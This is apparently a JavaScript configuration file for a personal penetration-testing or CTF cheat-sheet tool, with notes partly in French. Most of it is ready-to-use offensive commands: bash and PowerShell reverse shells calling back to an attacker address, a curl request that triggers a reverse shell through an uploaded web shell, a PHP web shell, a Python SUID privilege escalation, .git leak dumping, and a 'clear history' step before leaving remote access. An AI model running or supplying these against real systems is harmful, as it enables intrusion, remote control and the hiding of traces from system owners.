const toolsMiscConfig = {
  "background": "../assets/images/atlantis.png",
  "tools":
  [
    {
      "id": "autres",
      "name": "Others",
      "desc": "Other commands",
      "lines": [
        {
          "c": "---- Find file -----"
        },
        "find / -type f -name \"root.txt\" 2>/dev/null \n              find / -type f -name \"user.txt\" 2>/dev/null",
        {
          "c": "---- Find SUID -----"
        },
        "find / -user root -perm -4000 -type f 2>/dev/null",
        {
          "c": "---- Find Python -----"
        },
        "find / -perm -4000 2>/dev/null | grep python",
        {
          "c": "---- Priv Esc -----"
        },
        "Python PrivEsc : https://gtfobins.org/gtfobins/python/#shell \n              python -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'",
        {
          "c": "---- ReverseShell Cheat -----"
        },
        "https://pentestmonkey.net/cheat-sheet/shells/reverse-shell-cheat-sheet",
        {
          "c": "---- Reverse Shell cmd  -----"
        },
        "nc -lvnp 443\n            rlwrap nc -lvnp 443\n            curl \"http://MACHINE_IP/uploads/documents/shell.phtml?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/10.64.85.171/4444+0>%261'\"",
        {
          "c": "---- Reverse Shell one-liner (bash) -----"
        },
        "bash -c 'bash -i >& /dev/tcp/IPADRESS/4444 0>&1'",
        {
          "c": "---- Reverse Shell one-liner (cmd / PowerShell) -----"
        },
        "powershell -nop -c \"$client = New-Object System.Net.Sockets.TCPClient('IPADRESS',4444);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendback2byte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendback2byte,0,$sendback2byte.Length);$stream.Flush()};$client.Close()\"",
        {
          "c": "---- php script .phtml ; .php5  -----"
        },
        {
          "ta": "          \n            <?php\n            if(isset($_GET['cmd'])) {\n                echo \"<pre>\" . shell_exec($_GET['cmd']) . \"</pre>\";\n            }\n            ?>\n          "
        }
      ]
    },
    {
      "id": "filesearch",
      "name": "File search",
      "desc": "Finding files commands",
      "lines": [
        {
          "c": "---- Recherche un fichier -----"
        },
        "[Trouver un fichier contenant un mot] — find / -type f -name \"*flag*\" 2>/dev/null",
        "[Trouver par extension] — find / -type f -name \"*.txt\" 2>/dev/null",
        {
          "c": "---- Search for IP address -----"
        },
        "[Trouver fichiers contenant une IP] — grep -RlE \"([0-9]{1,3}\\.){3}[0-9]{1,3}\" /chemin 2>/dev/null",
        "[Voir lignes contenant une IP] — grep -RniE \"([0-9]{1,3}\\.){3}[0-9]{1,3}\" /chemin",
        {
          "c": "---- Get info on file -----"
        },
        "[Voir infos complètes] — stat /file",
        "[Trouver fichiers exécutables par tous] — find / -type f -perm -o=x 2>/dev/null",
        "[Trouver fichiers 755] — find / -type f -perm 755 2>/dev/null",
        {
          "c": "---- Nombre de lignes -----"
        },
        "[Compter lignes] — wc -l /fichier.txt",
        "[Compter lignes (output propre)] — wc -l < /fichier.txt",
        {
          "c": "---- Trouver le SHA1 HASH du fichier -----"
        },
        "[SHA1] — sha1sum /fichier",
        "[SHA256] — sha256sum /fichier",
        {
          "c": "---- SUID Files (Privilege Escalation) -----"
        },
        "[Trouver fichiers SUID] — find / -type f -perm -4000 2>/dev/null",
        "[Trouver fichiers SUID + exécutables] — find / -type f -perm -u=x -perm -4000 2>/dev/null",
        {
          "c": "---- SGID Files -----"
        },
        "[Trouver fichiers SGID] — find / -type f -perm -2000 2>/dev/null",
        {
          "c": "---- World-Writable Files -----"
        },
        "[Fichiers modifiables par tout le monde] — find / -type f -perm -o=w 2>/dev/null",
        "[Dossiers modifiables par tout le monde] — find / -type d -perm -o=w 2>/dev/null",
        {
          "c": "---- Executable Files -----"
        },
        "[Trouver fichiers exécutables] — find / -type f -executable 2>/dev/null",
        "[Trouver fichiers exécutables par others] — find / -type f -perm -o=x 2>/dev/null",
        {
          "c": "---- Search Inside Files -----"
        },
        "[Chercher un mot dans les fichiers] — grep -Rni \"mot\" /chemin 2>/dev/null",
        "[Chercher un motif regex] — grep -RniE \"regex\" /chemin 2>/dev/null",
        {
          "c": "---- File Type Identification -----"
        },
        "[Identifier type du fichier] — file /chemin/fichier",
        "[Voir contenu lisible d’un binaire] — strings /chemin/fichier",
        {
          "c": "---- File Size / Sorting -----"
        },
        "[Lister fichiers par taille] — find / -type f -exec ls -lh {} \\; | sort -k5 -h",
        "[Trouver fichiers > 10MB] — find / -type f -size +10M"
      ]
    },
    {
      "id": "gitdump",
      "name": "Git dump",
      "desc": "Exploiter une fuite .git",
      "lines": [
        {
          "c": "---- Télécharger le .git -----"
        },
        {
          "cmd": "[Télécharger .git] — wget -r -np -nH --cut-dirs=1 http://site/.git/",
          "color": "rgb(255, 0, 212)"
        },
        {
          "cmd": "[Rebuild repo] — git reset --hard",
          "color": "rgb(255, 0, 212)"
        },
        {
          "c": "---- Lister les objets -----"
        },
        "[Lister objets] — find .git/objects -type f",
        {
          "cmd": "[Construire SHA‑1] — dossier + nom_fichier → ex: 25/abcd → SHA1 = 25abcd",
          "color": "rgb(255, 0, 212)"
        },
        {
          "c": "---- Vérifier type d’objet -----"
        },
        "[Type] — git cat-file -t SHA1",
        "[Chercher blobs] — git cat-file -t [SHA1] | grep blob",
        {
          "c": "---- Lire le contenu -----"
        },
        {
          "cmd": "[Afficher blob] — git cat-file -p [SHA1]",
          "color": "rgb(255, 0, 212)"
        },
        "[Chercher flag] — git cat-file -p [SHA1] | grep -i flag",
        {
          "c": "---- Trouver objets cachés -----"
        },
        "[Objets non référencés] — git fsck --lost-found",
        "[Commits supprimés] — git log --all --oneline",
        {
          "c": "---- Résumé stratégique -----"
        },
        "[Flag souvent ici] — blobs non référencés (pas dans index, pas dans HEAD)",
        "[Ne pas utiliser] — index.html dans objects/ = FAUX fichiers générés par le serveur",
        {
          "c": "---- Commande simplifier pour lire le fichier ----------------"
        },
        {
          "cmd": "python3 -c \"import zlib,sys;print(zlib.decompress(sys.stdin.buffer.read()))\" < 965c580fee91d852e5b19a8290da02d2926523",
          "color": "rgb(255, 0, 0)"
        },
        {
          "c": "---- Autre outils pour simplifier le git-dump ----------------"
        },
        "pip install git-dumper"
      ]
    },
    {
      "id": "quit",
      "name": "Quit",
      "desc": "What to do before quitting remote acces",
      "lines": [
        {
          "c": "---- Télécharger le .git -----"
        },
        "[Clear history] History -c"
      ]
    },
    {
      "id": "init",
      "name": "Init",
      "desc": "Commandes de démarrage / initialisation",
      "lines": [
        {
          "c": "---- Démarrer les shells (ttyd) -----"
        },
        "[Démarrer ttyd] — scripts/ttyd-shells.sh start",
        {
          "c": "---- Monter le partage réseau -----"
        },
        "[Mount CIFS PartageLocal] — sudo mount -t cifs //192.168.4.120/PartageLocal /mnt/PartageLocal -o username=GothamBlood,uid=$(id -u),gid=$(id -g),file_mode=0777,dir_mode=0777"
      ]
    }
  ]
};
